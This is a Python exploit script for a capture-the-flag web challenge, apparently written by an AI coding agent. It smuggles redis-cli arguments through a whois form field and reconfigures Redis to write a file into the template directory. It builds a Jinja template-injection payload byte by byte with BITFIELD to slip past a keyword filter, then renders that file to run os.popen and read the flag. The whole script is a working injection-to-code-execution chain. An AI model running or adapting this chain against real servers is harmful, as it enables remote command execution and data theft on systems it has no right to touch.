#!/usr/bin/env python3
import re
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = os.environ.get("CHAL_BASE", "http://e8fe605d01e94475a3eb418ecd20d9420.chal2.teagod.tech:8003").rstrip("/")
OUT = Path(__file__).resolve().parent / "solve_ssti_redis"
OUT.mkdir(exist_ok=True)

TARGET = "{{cycler.__init__.__globals__.os.popen('/flag').read()}}"
INITIAL_CHARS = list(TARGET)
masked_ranges = []
for token in ["/flag", "globals", "exec", "popen", "read"]:
    start = TARGET.find(token)
    if start >= 0:
        masked_ranges.append((start, start + len(token)))
for i, ch in enumerate(INITIAL_CHARS):
    if ch in "_'/" or any(start <= i < end for start, end in masked_ranges):
        INITIAL_CHARS[i] = "a"
INITIAL = "".join(INITIAL_CHARS)
NAME = "sstipwn"

assert len(TARGET) == len(INITIAL), (len(TARGET), len(INITIAL))
assert "_" not in INITIAL and "'" not in INITIAL and "/" not in INITIAL and "flag" not in INITIAL

def api(domain, timeout=10):
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=urllib.parse.urlencode({"domain": domain}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-solve-ssti-redis"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

def redis(cmd, timeout=10):
    st, out = api(f"-h 127.0.0.1 -p 6379 {cmd}", timeout=timeout)
    return st, out

def must(cmd):
    st, out = redis(cmd)
    if st != 200 or not (out.startswith("+OK") or out.startswith(":") or out.startswith("$") or out.startswith("*")):
        raise RuntimeError(f"{cmd} => {st} {out[:200]}")
    return out

def render(name):
    url = BASE + "/render?" + urllib.parse.urlencode({"tpl": name})
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

log = []
for cmd in [
    "FLUSHDB",
    "CONFIG SET dir /app/tpl",
    f"CONFIG SET dbfilename {NAME}.tpl",
    f"SET {NAME} {INITIAL}",
]:
    st, out = redis(cmd)
    log.append(f"{cmd} => {st} {out[:300]}")
    if st != 200:
        raise SystemExit("\n".join(log))

target = TARGET.encode()
bitfield_parts = ["BITFIELD", NAME]
for i, want in enumerate(target):
    bitfield_parts += ["SET", "u8", str(i * 8), str(want)]
st, out = redis(" ".join(bitfield_parts), timeout=20)
log.append(f"BITFIELD full payload => {st} {out[:1000]}")
if st != 200:
    raise SystemExit("\n".join(log))

for cmd in ["GET " + NAME, "SAVE"]:
    st, out = redis(cmd)
    log.append(f"{cmd} => {st} {out[:500]}")
    if st != 200:
        raise SystemExit("\n".join(log))

st, body = render(NAME)
log.append(f"render {NAME} => {st}\n{body[:3000]}")
(OUT / "run.log").write_text("\n".join(log), errors="replace")
(OUT / "render.body").write_text(body, errors="replace")
print("\n".join(log))

m = re.search(r"NHNC\{[^}\s]+\}", body)
if m:
    print("FLAG", m.group(0))
    sys.exit(0)
sys.exit(1)
